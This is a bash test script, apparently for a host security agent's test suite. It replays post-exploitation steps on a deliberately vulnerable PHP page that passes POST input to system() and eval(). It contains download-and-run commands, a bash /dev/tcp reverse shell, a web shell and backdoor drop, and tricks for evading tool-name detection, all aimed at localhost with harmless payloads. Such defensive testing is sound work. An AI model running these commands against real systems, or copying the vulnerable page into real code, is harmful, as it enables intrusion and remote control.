#!/usr/bin/env bash
# Replays what attackers do after breaking into a PHP application. The commands
# are modelled on reports about the exploitation of PHP2Shell (CVE-2026-109618
# and CVE-2026-109619) in 2026.
#
# The exploit itself is replaced by a page that runs what it is given, because
# the result is the same: commands started by a PHP worker. The downloads are
# harmless and come from this machine.
source "$(dirname "$0")/lib.sh"

php=$2
marks=/run/torju-marks

for dir in /srv /usr/local/sbin /usr/local/bin $marks; do
    mkdir -p $dir
    mount -t tmpfs -o mode=755 tmpfs $dir
done
mount -t tmpfs -o mode=1777 tmpfs /tmp
chown www-data $marks
ip link set lo up

# What the attacker's server offers. The programs create the file they are given.
mkdir /srv/attacker /srv/www
cp /usr/bin/touch /srv/attacker/nfs
cat >/srv/attacker/s <<EOF
touch $marks/script
EOF
printf '#!/bin/sh\ntouch "$1"\n' >/srv/attacker/beacon.sh
(cd /srv/attacker && exec python3 -m http.server -b 127.0.0.1 8000) >/dev/null 2>&1 &

cat >/srv/www/vulnerable.php <<'EOF'
<?php
if (isset($_POST['shell'])) system($_POST['shell']);
if (isset($_POST['php'])) eval($_POST['php']);
EOF
chown -R www-data /srv/www
cat >/usr/local/sbin/fake-sendmail <<EOF
#!/bin/sh
cat >$marks/mail
EOF
chmod +x /usr/local/sbin/fake-sendmail
# A static program that has the name of a network tool.
cp "$(readlink -f /sbin/ldconfig)" /usr/local/bin/socat
cat >$work/fpm.conf <<EOF
[global]
error_log = $work/fpm.log
[www]
user = www-data
group = www-data
listen = 127.0.0.1:9000
pm = static
pm.max_children = 3
php_admin_value[sendmail_path] = /usr/local/sbin/fake-sendmail
EOF

fpm=$(basename "$(ls "$php"/usr/sbin/php-fpm*)")
cp "$php/usr/sbin/$fpm" /usr/local/sbin/
libraries=$(find "$php" -name '*.so*' -printf '%h\n' | sort -u | paste -sd:)
start_php() {
    LD_LIBRARY_PATH=$libraries /usr/local/sbin/"$fpm" -n -F -y $work/fpm.conf >/dev/null 2>&1 &
    server=$!
    for _ in $(seq 50); do in_php 'echo "ready";' 2>/dev/null | grep -q ready && return; sleep 0.1; done
    echo "PHP did not start:"; cat $work/fpm.log
    exit 1
}
stop_php() { kill $server; wait $server; }
in_shell() { python3 "$here/fastcgi.py" /srv/www/vulnerable.php "shell=$1"; }
in_php() { python3 "$here/fastcgi.py" /srv/www/vulnerable.php "php=$1"; }

# Whether an action creates the file `mark`.
creates() {
    local mark=$1; shift
    "$@" >/dev/null 2>&1
    for _ in $(seq 10); do [ -e $marks/"$mark" ] && return 0; sleep 0.1; done
    return 1
}
listen_and_send() {
    python3 - "$1" <<'EOF' &
import socket, sys
with socket.create_server(("127.0.0.1", 4444)) as server:
    server.settimeout(3)
    try:
        connection, _ = server.accept()
        connection.settimeout(2)
        connection.sendall(sys.argv[1].encode() + b"\n")
        while connection.recv(4096):
            pass
    except OSError:
        pass
EOF
    listener=$!
    sleep 0.3
}

url=http://127.0.0.1:8000
bot() { in_shell "cd /tmp; wget -q $url/nfs; chmod 777 nfs; ./nfs $marks/bot"; }
piped_script() { in_shell "wget -q $url/s -O- | sh"; }
detached() { in_shell "(setsid sh -c 'sleep 0.3; curl -s $url/nfs -o $marks/detached' >/dev/null 2>&1 &)"; }
loader() { in_shell "$(ls /lib64/ld-linux-x86-64.so.2 /lib/ld-linux-aarch64.so.1 2>/dev/null) /usr/bin/wget -q $url/nfs -O $marks/loader"; }
tool_in_chroot() { in_shell "unshare -r /usr/sbin/chroot /usr/local/bin /socat --version && touch $marks/chroot"; }
other_tool_same_path() { in_shell "unshare -rm sh -c 'mount -t tmpfs t /usr/local/bin && cp /usr/bin/touch /usr/local/bin/socat && /usr/local/bin/socat $marks/path'"; }
backdoor() { in_php "copy('$url/nfs', '/tmp/CPconfigdaemon'); chmod('/tmp/CPconfigdaemon', 0755); proc_close(proc_open(['/tmp/CPconfigdaemon', '$marks/backdoor'], [], \$pipes));"; }
beacon() { in_php "copy('$url/beacon.sh', '/tmp/beacon.sh');"; in_shell "sh /tmp/beacon.sh $marks/beacon"; }
reverse_shell() {
    listen_and_send "touch $marks/reverse; exit"
    in_shell "bash -c 'bash -i >&/dev/tcp/127.0.0.1/4444 0>&1'"
    wait $listener
}
web_shell() {
    in_php "file_put_contents('/srv/www/shell.php', '<?php touch(\"$marks/webshell\"); system(\$_POST[\"c\"]);');"
    python3 "$here/fastcgi.py" /srv/www/shell.php "c=touch $marks/webshell-command"
}
send_mail() { in_php "mail('a@example.com', 'subject', 'body');"; }
reset() { rm -rf ${marks:?}/* /tmp/* /srv/www/shell.php; }

tools=(bot piped_script detached loader tool_in_chroot other_tool_same_path)
marks_of_tools=(bot script detached loader chroot path)
check_tools() {
    for i in "${!tools[@]}"; do "$1" "${tools[i]//_/ }" creates "${marks_of_tools[i]}" "${tools[i]}"; done
}

echo "== control: every attack works without the agent"
start_php
[ "$(in_php 'echo posix_getuid();' | tail -1)" != 0 ] && pass "PHP does not run as root" || fail "PHP does not run as root"
check_tools allowed
allowed "backdoor" creates backdoor backdoor
allowed "beacon" creates beacon beacon
allowed "reverse shell" creates reverse reverse_shell
allowed "web shell" creates webshell web_shell
allowed "command in the web shell" creates webshell-command true
allowed "mail" creates mail send_mail
reset

echo "== default policy, PHP was already running"
start
check_tools denied
denied "backdoor" creates backdoor backdoor
known_gap "beacon" creates beacon beacon
known_gap "reverse shell" creates reverse reverse_shell
known_gap "web shell" creates webshell web_shell
allowed "mail" creates mail send_mail
allowed "administrators can use the same tools" wget -q $url/s -O /dev/null
logged "event for a tool" '"action":"block","rule":"service-tools","path":"[^"]*/wget".*"uid":33'
logged "event for a shell" '"action":"alert","rule":"service-shells".*"comm":"php-fpm'
stop
stop_php
reset

echo "== shells blocked, PHP starts after the agent"
printf '[builtin]\nservice-shells = "block"\n' >$work/config.toml
start --config $work/config.toml
start_php
check_tools denied
denied "backdoor" creates backdoor backdoor
denied "beacon" creates beacon beacon
denied "reverse shell" creates reverse reverse_shell
known_gap "web shell" creates webshell web_shell
denied "command in the web shell" creates webshell-command true
allowed "PHP still answers" creates page in_php "touch('$marks/page');"
allowed "administrators can use shells" sh -c 'bash -c true'
stop
stop_php

finish
